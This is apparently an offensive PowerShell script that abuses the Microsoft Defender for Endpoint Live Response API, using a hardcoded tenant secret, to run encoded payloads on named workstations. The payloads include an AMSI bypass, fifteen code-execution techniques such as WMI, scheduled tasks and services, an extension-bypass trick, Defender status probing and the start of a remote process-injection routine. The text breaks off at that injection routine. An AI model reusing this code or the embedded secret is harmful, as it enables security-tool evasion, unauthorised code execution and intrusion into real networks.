# ============================================================
# ITER16 — ULTIMATE CONSOLIDATION MEGA SCRIPT
# Consolidates ALL 66+ techniques from iter1-15f into one
# comprehensive stress test with autonomous iteration
# ============================================================
# STREAM 1: Execution stress (all 15 methods × all delivery paths × wrapper variations)
# STREAM 2: Injection + cross-session + DLL sideload
# STREAM 3: Persistence + cross-reboot cycle
# STREAM 4: Credential extraction deep dive
# STREAM 5: C2 channels full cycle
# STREAM 6: AH OPSEC audit + DeviceInfo verification
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1      = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2      = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3      = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
    ws4      = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
    fs1      = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
    blackhat = 'e0d53a7597eb5d4ef6193a76076064e3c45c409e'
}

Write-Output "=== ITER16 MEGA CONSOLIDATION ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
Write-Output ""

# ============================================================
# AUTH + HELPER FUNCTIONS
# ============================================================
$tokenBody = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout = 300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i16_$testName"
        Commands = @(@{
            type    = 'RunScript'
            params  = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                        @{ key = 'Args'; value = $b64 })
        })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $maxRetries = 5
    $actionId = $null
    for ($retry = 0; $retry -lt $maxRetries; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id
            Write-Host "[$testName] ActionId=$actionId"
            break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE_SESSION - wait 30s ($($retry+1)/$maxRetries)"
                Start-Sleep 30
            } else {
                Write-Host "[$testName] SUBMIT_ERR: $_"
                if ($retry -eq $maxRetries - 1) { return @{ Status = 'SUBMIT_FAIL'; Output = "$_" } }
                Start-Sleep 15
            }
        }
    }
    if (-not $actionId) { return @{ Status = 'SUBMIT_FAIL'; Output = 'max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10
        Ensure-Token
        try {
            $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($status.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw.Length -gt 50 -and $raw[0] -eq '{') {
                        $parsed = $raw | ConvertFrom-Json
                        $output = $parsed.script_output
                        if ($parsed.script_errors) { $output += "`nERRORS: $($parsed.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "OUTPUT_FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status = $status.status; Output = $output; ActionId = $actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT after $timeout`s"
    return @{ Status = 'TIMEOUT'; Output = ''; ActionId = $actionId }
}

function Run-Args {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$argsPayload, [int]$timeout = 180)
    Ensure-Token
    $body = @{
        Comment  = "i16_$testName"
        Commands = @(@{
            type    = 'RunScript'
            params  = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' },
                        @{ key = 'Args'; value = $argsPayload })
        })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName (Args) $(Get-Date -Format 'HH:mm:ss')"
    $maxRetries = 3
    $actionId = $null
    for ($retry = 0; $retry -lt $maxRetries; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') { Start-Sleep 30 }
            else { if ($retry -eq $maxRetries - 1) { return @{ Status = 'SUBMIT_FAIL'; Output = "$_" } }; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status = 'SUBMIT_FAIL'; Output = 'max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($status.status)"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output; return @{ Status = $status.status; Output = $output }
            }
        } catch {}
    }
    return @{ Status = 'TIMEOUT'; Output = '' }
}

function Run-MultiCmd {
    param([string]$testName, [string]$machineId, [string]$machineName, [array]$commands, [int]$timeout = 300)
    Ensure-Token
    $body = @{ Comment = "i16_$testName"; Commands = $commands } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] MULTI-CMD ($($commands.Count) cmds) on $machineName $(Get-Date -Format 'HH:mm:ss')"
    try {
        $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
        $actionId = $resp.id
    } catch { return @{ Status = 'SUBMIT_FAIL'; Output = "$_" } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $s = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($s.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($s.status)"
                $outputs = @()
                for ($i = 0; $i -lt $commands.Count; $i++) {
                    try {
                        $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$i)" -Headers $script:headers
                        $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                        if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $outputs += $p.script_output } else { $outputs += $raw }
                    } catch { $outputs += "FETCH_ERR_$i" }
                }
                $combined = $outputs -join "`n---`n"
                Write-Host $combined
                return @{ Status = $s.status; Output = $combined }
            }
        } catch {}
    }
    return @{ Status = 'TIMEOUT'; Output = '' }
}

function Run-AH {
    param([string]$name, [string]$query)
    Ensure-Token
    Write-Host "`n[AH_$name]"
    try {
        $body = @{ Query = $query } | ConvertTo-Json
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $body
        Write-Host "  Rows: $($r.Results.Count)"
        foreach ($row in $r.Results) {
            $vals = ($row.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ' | '
            Write-Host "  $vals"
        }
        return $r.Results
    } catch { Write-Host "  ERR: $_"; return @() }
}

$results = @{}

# ============================================================
# PHASE 0: DETECT ONLINE MACHINES
# ============================================================
Write-Host "`n========================================="
Write-Host "PHASE 0: MACHINE DISCOVERY"
Write-Host "========================================="

$onlineMachines = @{}

# Primary: DeviceInfo AH query (near real-time, no caching issues)
Write-Host "  --- DeviceInfo AH (real-time) ---"
Ensure-Token
try {
    $ahQuery = "DeviceInfo | where Timestamp > ago(30m) | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp, OSPlatform, SensorHealthState"
    $ahBody = @{ Query = $ahQuery } | ConvertTo-Json
    $ahResult = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $ahBody
    foreach ($row in $ahResult.Results) {
        $devName = $row.DeviceName.ToLower() -replace '\..*$', ''
        $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
        Write-Host "  AH: $devName seen=${ago}min ago OS=$($row.OSPlatform) health=$($row.SensorHealthState)"
        if ($allMachines.ContainsKey($devName) -and $ago -lt 30) {
            $onlineMachines[$devName] = $allMachines[$devName]
        }
    }
} catch { Write-Host "  AH query error: $_" }

# Fallback: lastSeen API (has caching issues but covers edge cases)
Write-Host "  --- lastSeen API (cached, may be stale) ---"
foreach ($name in ($allMachines.Keys | Sort-Object)) {
    Ensure-Token
    try {
        $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
        $lastSeen = [DateTime]::Parse($m.lastSeen)
        $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - $lastSeen.ToUniversalTime()).TotalMinutes)
        $isOnline = $agoMin -lt 30
        $ahStatus = if ($onlineMachines.ContainsKey($name)) { ' (AH=ONLINE)' } else { '' }
        Write-Host "  $name : health=$($m.healthStatus) lastSeen=$($m.lastSeen) (${agoMin}min ago) $(if($isOnline){'ONLINE'}else{'OFFLINE'})$ahStatus"
        if ($isOnline -and -not $onlineMachines.ContainsKey($name)) { $onlineMachines[$name] = $allMachines[$name] }
    } catch { Write-Host "  $name : ERR=$_" }
}

if ($onlineMachines.Count -eq 0) {
    Write-Host "`nNO MACHINES ONLINE - cannot proceed"
    Write-Host "*** WAITING FOR MACHINES ***"
    Write-Host "Re-run this script when machines are online."
    exit 0
}

Write-Host "`nONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count)/$($allMachines.Count))"

# Pick primary machine for Stream 1 (prefer ws1 > ws2 > ws3 > any)
$primary = $null; $primaryId = $null
foreach ($pref in @('ws1','ws2','ws3','ws4','fs1','blackhat')) {
    if ($onlineMachines.ContainsKey($pref)) { $primary = $pref; $primaryId = $onlineMachines[$pref]; break }
}
Write-Host "PRIMARY: $primary"

# Pick secondary for injection (prefer ws2 PPL=0x00)
$secondary = $null; $secondaryId = $null
foreach ($pref in @('ws2','ws3','ws1','fs1')) {
    if ($onlineMachines.ContainsKey($pref) -and $pref -ne $primary) { $secondary = $pref; $secondaryId = $onlineMachines[$pref]; break }
}
if (-not $secondary -and $onlineMachines.Count -ge 1) { $secondary = $primary; $secondaryId = $primaryId }
Write-Host "SECONDARY: $secondary"

# ============================================================
# STREAM 1: EXECUTION MEGA STRESS TEST
# All 15 methods + all delivery paths + wrapper + context
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 1: EXECUTION MEGA STRESS [$primary]"
Write-Host "========================================="

# S1A: ALL 15 METHODS via B64 (comprehensive single payload)
$s1a_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== 15_METHODS_STRESS ==="
Write-Output "HOST: $(hostname) USER: $(whoami) PID: $PID LANG: $($ExecutionContext.SessionState.LanguageMode)"
$r = @{}

# M1: Direct PS
$r['M01_DirectPS'] = "user=$(whoami) host=$(hostname) pid=$PID"

# M2: ScriptBlock::Create
$sb = [ScriptBlock]::Create('Write-Output "M02:$($env:USERNAME)@$($env:COMPUTERNAME)"')
$r['M02_ScriptBlock'] = (& $sb 2>&1) -join ''

# M3: IEX
$r['M03_IEX'] = (Invoke-Expression 'Write-Output "M03:pid=$PID"' 2>&1) -join ''

# M4: cmd.exe /c
$r['M04_Cmd'] = (& cmd.exe /c "echo M04:%USERNAME%@%COMPUTERNAME%" 2>&1).Trim()

# M5: Nested PS
$r['M05_NestedPS'] = (& powershell.exe -NoP -C 'Write-Output "M05:$PID"' 2>&1).Trim()

# M6: .NET Process::Start
$si = New-Object Diagnostics.ProcessStartInfo
$si.FileName = 'cmd.exe'; $si.Arguments = '/c echo M06:dotnet'; $si.UseShellExecute = $false
$si.RedirectStandardOutput = $true; $si.CreateNoWindow = $true
$p6 = [Diagnostics.Process]::Start($si)
$r['M06_DotNetProc'] = $p6.StandardOutput.ReadToEnd().Trim(); $p6.WaitForExit()

# M7: WMI Win32_Process.Create
if (-not (Test-Path 'C:\Temp')) { New-Item 'C:\Temp' -ItemType Directory -Force | Out-Null }
Remove-Item 'C:\Temp\i16_m7.txt' -Force -EA SilentlyContinue
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c echo M07_WMI > C:\Temp\i16_m7.txt' | Out-Null
Start-Sleep 2
$r['M07_WMI'] = if (Test-Path 'C:\Temp\i16_m7.txt') { (Get-Content 'C:\Temp\i16_m7.txt').Trim() } else { 'NO_FILE' }
Remove-Item 'C:\Temp\i16_m7.txt' -Force -EA SilentlyContinue

# M8: Start-Process
Remove-Item 'C:\Temp\i16_m8.txt' -Force -EA SilentlyContinue
Start-Process cmd.exe -ArgumentList '/c echo M08_START > C:\Temp\i16_m8.txt' -Wait -NoNewWindow
Start-Sleep 1
$r['M08_StartProc'] = if (Test-Path 'C:\Temp\i16_m8.txt') { (Get-Content 'C:\Temp\i16_m8.txt').Trim() } else { 'NO_FILE' }
Remove-Item 'C:\Temp\i16_m8.txt' -Force -EA SilentlyContinue

# M9: EncodedCommand (double-B64!)
$ecPayload = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M09:encoded"'))
$r['M09_EncodedCmd'] = (& powershell.exe -NoP -EncodedCommand $ecPayload 2>&1).Trim()

# M10: Reflection/Add-Type (C# in-memory)
$n = [char]10
$cs = 'using System;' + $n + 'public class I16M10 {' + $n + '    public static string Run() { return "M10:" + System.Diagnostics.Process.GetCurrentProcess().Id; }' + $n + '}'
try { Add-Type -TypeDefinition $cs -Language CSharp; $r['M10_Reflect'] = [I16M10]::Run() } catch { $r['M10_Reflect'] = "ERR:$_" }

# M11: File write + execute
$tmp11 = 'C:\Temp\i16_m11.ps1'
'Write-Output "M11:file_exec_$PID"' | Set-Content $tmp11
$r['M11_FileExec'] = (& $tmp11 2>&1) -join ''
Remove-Item $tmp11 -Force -EA SilentlyContinue

# M12: Dot-source
$tmp12 = 'C:\Temp\i16_m12.ps1'
'Write-Output "M12:dotsource_$PID"' | Set-Content $tmp12
$r['M12_DotSource'] = (. $tmp12 2>&1) -join ''
Remove-Item $tmp12 -Force -EA SilentlyContinue

# M13: WScript.Shell COM
try {
    $ws = New-Object -ComObject WScript.Shell
    $exec = $ws.Exec('cmd.exe /c echo M13:wscript')
    Start-Sleep 1
    $r['M13_WScript'] = $exec.StdOut.ReadAll().Trim()
} catch { $r['M13_WScript'] = "ERR:$_" }

# M14: Scheduled Task
Remove-Item 'C:\Temp\i16_m14.txt' -Force -EA SilentlyContinue
& schtasks /create /tn "i16_m14" /tr "cmd /c echo M14_SCHTASK > C:\Temp\i16_m14.txt" /sc once /st 00:00 /f 2>&1 | Out-Null
& schtasks /run /tn "i16_m14" 2>&1 | Out-Null
Start-Sleep 3
$r['M14_SchTask'] = if (Test-Path 'C:\Temp\i16_m14.txt') { (Get-Content 'C:\Temp\i16_m14.txt').Trim() } else { 'NO_FILE' }
& schtasks /delete /tn "i16_m14" /f 2>&1 | Out-Null
Remove-Item 'C:\Temp\i16_m14.txt' -Force -EA SilentlyContinue

# M15: Service
Remove-Item 'C:\Temp\i16_m15.txt' -Force -EA SilentlyContinue
& sc.exe create i16_m15 binPath= "cmd /c echo M15_SVC > C:\Temp\i16_m15.txt" type= own start= demand 2>&1 | Out-Null
& sc.exe start i16_m15 2>&1 | Out-Null
Start-Sleep 3
$r['M15_Service'] = if (Test-Path 'C:\Temp\i16_m15.txt') { (Get-Content 'C:\Temp\i16_m15.txt').Trim() } else { 'NO_FILE' }
& sc.exe delete i16_m15 2>&1 | Out-Null
Remove-Item 'C:\Temp\i16_m15.txt' -Force -EA SilentlyContinue

# Summary
$pass = 0; $fail = 0
foreach ($k in ($r.Keys | Sort-Object)) {
    $v = $r[$k]
    $status = if ($v -and $v -notmatch '^ERR:|^NO_FILE$') { $pass++; 'PASS' } else { $fail++; 'FAIL' }
    Write-Output "${k}: [${status}] $v"
}
Write-Output "`nMETHODS: $pass/15 pass $fail/15 fail"

# CONTEXT DUMP
Write-Output "`n=== CONTEXT ==="
Write-Output "SELF: $(whoami) PID=$PID LANG=$($ExecutionContext.SessionState.LanguageMode)"
$privs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
Write-Output "PRIVS: $privs enabled"
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue).ParentProcessId
$parentProc = Get-Process -Id $parent -EA SilentlyContinue
Write-Output "PARENT: $($parentProc.ProcessName) PID=$parent"
$msSense = Get-Process MsSense -EA SilentlyContinue
Write-Output "MSSENSE: PID=$($msSense.Id) WS=$([math]::Round($msSense.WS/1MB))MB"
Write-Output "ALL_SAME: $(('M01','M04','M05') | ForEach-Object { $r[$_ + '_DirectPS'] -ne $null -or $r[$_ + '_Cmd'] -ne $null } | Select -First 1)"
Write-Output "*** 15METHODS_COMPLETE ***"
'@
$results['S1A_15METHODS'] = Run-B64 -testName 'S1A_15METHODS' -machineId $primaryId -machineName $primary -code $s1a_code -timeout 360
Start-Sleep 15

# S1B: ARGS DELIVERY VARIATIONS (forbidden char stress)
Write-Host "`n--- S1B: Args Delivery Variations ---"

$argsTests = @{
    'S1B1_SIMPLE'     = 'Write-Output "SIMPLE: ok"'
    'S1B2_MULTI_STMT' = '$a=1; $b=2; Write-Output "SUM=$($a+$b)"'
    'S1B3_SCRIPTBLK'  = '$sb=[ScriptBlock]::Create("whoami"); Write-Output "SB=$(& $sb)"'
    'S1B4_IEX'        = 'IEX ''Write-Output "IEX: $PID"'''
    'S1B5_SUBEXPR'    = '$x="PROOF"; Write-Output "VAR=$x PID=$PID HOST=$(hostname)"'
    'S1B6_FOREACH'    = '''a'',''b'',''c'' | % { Write-Output "ITEM:$_" }'
    'S1B7_ENV'        = 'Write-Output "ENV: USER=$env:USERNAME COMP=$env:COMPUTERNAME OS=$env:OS"'
}
foreach ($name in ($argsTests.Keys | Sort-Object)) {
    $results[$name] = Run-Args -testName $name -machineId $primaryId -machineName $primary -argsPayload $argsTests[$name]
    Start-Sleep 12
}

# S1C: MULTI-COMMAND API (2x and 5x RunScript)
Write-Host "`n--- S1C: Multi-Command API ---"

$b64_1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI1: $(whoami)@$(hostname)"'))
$b64_2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI2: pid=$PID lang=$($ExecutionContext.SessionState.LanguageMode)"'))
$multiCmds = @(
    @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = $b64_1 }) },
    @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = $b64_2 }) }
)
$results['S1C_MULTI2'] = Run-MultiCmd -testName 'S1C_MULTI2' -machineId $primaryId -machineName $primary -commands $multiCmds
Start-Sleep 15

# S1D: EXTENSION BYPASS (.py, .txt execute as PowerShell)
Write-Host "`n--- S1D: Extension Bypass ---"

$pyB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PY_EXEC: user=$(whoami) host=$(hostname) pid=$PID ext=.py"'))
$pyBody = @{
    Comment  = 'i16_S1D_PY'
    Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'test14.py' }, @{ key = 'Args'; value = $pyB64 }) })
} | ConvertTo-Json -Depth 10
Write-Host "[S1D_PY] START on $primary"
try {
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$primaryId/runliveresponse" -Method POST -Headers $script:headers -Body $pyBody
    $deadline = (Get-Date).AddSeconds(180)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        $s = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)" -Headers $script:headers
        if ($s.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
            Write-Host "[S1D_PY] $($s.status)"
            try { $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                  $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                  if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; Write-Host $p.script_output; $results['S1D_PY'] = @{ Status = $s.status; Output = $p.script_output } }
            } catch {}
            break
        }
    }
} catch { Write-Host "[S1D_PY] ERR: $_"; $results['S1D_PY'] = @{ Status = 'FAIL'; Output = "$_" } }
Start-Sleep 15

$txtB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "TXT_EXEC: user=$(whoami) pid=$PID ext=.txt"'))
$txtBody = @{
    Comment  = 'i16_S1D_TXT'
    Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'test14.txt' }, @{ key = 'Args'; value = $txtB64 }) })
} | ConvertTo-Json -Depth 10
Write-Host "[S1D_TXT] START on $primary"
try {
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$primaryId/runliveresponse" -Method POST -Headers $script:headers -Body $txtBody
    $deadline = (Get-Date).AddSeconds(180)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        $s = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)" -Headers $script:headers
        if ($s.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
            Write-Host "[S1D_TXT] $($s.status)"
            try { $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($resp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                  $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                  if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; Write-Host $p.script_output; $results['S1D_TXT'] = @{ Status = $s.status; Output = $p.script_output } }
            } catch {}
            break
        }
    }
} catch { Write-Host "[S1D_TXT] ERR: $_"; $results['S1D_TXT'] = @{ Status = 'FAIL'; Output = "$_" } }
Start-Sleep 15

# S1E: WRAPPER/CONTEXT DEEP VERIFICATION
Write-Host "`n--- S1E: Wrapper + Context Deep Verify ---"

$s1e_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WRAPPER_CONTEXT_DEEP ==="

# SenseIR wrapper detection
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").ParentProcessId
$pp = Get-Process -Id $parent -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$parent"
$gp = (Get-CimInstance Win32_Process -Filter "ProcessId=$parent" -EA SilentlyContinue).ParentProcessId
$gpp = Get-Process -Id $gp -EA SilentlyContinue
Write-Output "GRANDPARENT: $($gpp.ProcessName) PID=$gp"

# Execution policy chain
Write-Output "EXEC_POLICY: $(Get-ExecutionPolicy)"
Write-Output "EXEC_POLICY_LIST: $(Get-ExecutionPolicy -List | Out-String)"

# Full privilege dump
$privLines = whoami /priv 2>&1
$enabled = ($privLines | Select-String 'Enabled').Count
$disabled = ($privLines | Select-String 'Disabled').Count
Write-Output "PRIVS: $enabled enabled, $disabled disabled, $($enabled+$disabled) total"

# Token info
$identity = [Security.Principal.WindowsIdentity]::GetCurrent()
Write-Output "TOKEN: AuthType=$($identity.AuthenticationType) IsSystem=$($identity.IsSystem) Name=$($identity.Name)"
Write-Output "GROUPS: $($identity.Groups.Count)"

# MsSense process tree
$msSense = Get-Process MsSense -EA SilentlyContinue
$senseIR = Get-Process SenseIR -EA SilentlyContinue
Write-Output "MSSENSE: PID=$($msSense.Id) WS=$([math]::Round($msSense.WS/1MB))MB PPL=$(try{$msSense.Handle;'accessible'}catch{'PPL-blocked'})"
Write-Output "SENSEIR: PID=$($senseIR.Id) PPL=$(try{$senseIR.Handle;'accessible'}catch{'PPL-blocked'})"

# PS transcript detection (side channel)
$transcripts = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\*Transcript*' -EA SilentlyContinue
Write-Output "TRANSCRIPTS: $($transcripts.Count) files"
if ($transcripts.Count -gt 0) {
    $latest = $transcripts | Sort-Object LastWriteTime -Descending | Select-Object -First 3
    foreach ($t in $latest) {
        Write-Output "  $($t.Name) size=$($t.Length) modified=$($t.LastWriteTime.ToString('HH:mm:ss'))"
    }
}

# SenseIR wrapper format detection
$cmdLine = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
Write-Output "CMDLINE: $cmdLine"

# Detect if AllSigned or Bypass
if ($cmdLine -match 'AllSigned') { Write-Output "WRAPPER_FORMAT: AllSigned" }
elseif ($cmdLine -match 'Bypass') { Write-Output "WRAPPER_FORMAT: Bypass" }
else { Write-Output "WRAPPER_FORMAT: Unknown" }

# Cross-script visibility (library check)
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$outFiles = Get-ChildItem $outDir -EA SilentlyContinue
$dlFiles = Get-ChildItem $dlDir -EA SilentlyContinue
Write-Output "PSSCRIPTOUTPUTS: $($outFiles.Count) files"
Write-Output "DOWNLOADS: $($dlFiles.Count) files"

# Defender status
try {
    $mpStatus = Get-MpComputerStatus -EA SilentlyContinue
    Write-Output "RT_PROTECTION: $($mpStatus.RealTimeProtectionEnabled)"
    Write-Output "BEHAVIOR_MON: $($mpStatus.BehaviorMonitorEnabled)"
    Write-Output "TAMPER: $($mpStatus.IsTamperProtected)"
    Write-Output "AMSI: $($mpStatus.AMServiceEnabled)"
} catch { Write-Output "DEFENDER_STATUS: ERR" }

Write-Output "*** WRAPPER_CONTEXT_COMPLETE ***"
'@
$results['S1E_CONTEXT'] = Run-B64 -testName 'S1E_CONTEXT' -machineId $primaryId -machineName $primary -code $s1e_code -timeout 240
Start-Sleep 15

# ============================================================
# STREAM 2: INJECTION + CROSS-SESSION (on secondary machine)
# ============================================================
Write-Host "`n========================================="
Write-Host "STREAM 2: INJECTION CYCLE [$secondary]"
Write-Host "========================================="

$s2a_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}
Write-Output "=== INJECTION_FULL_CHAIN ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I16Inj {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

# PPL-aware target selection
$targetNames = @('RuntimeBroker','WmiPrvSE','sihost','taskhostw','SearchIndexer','dllhost','conhost','explorer')
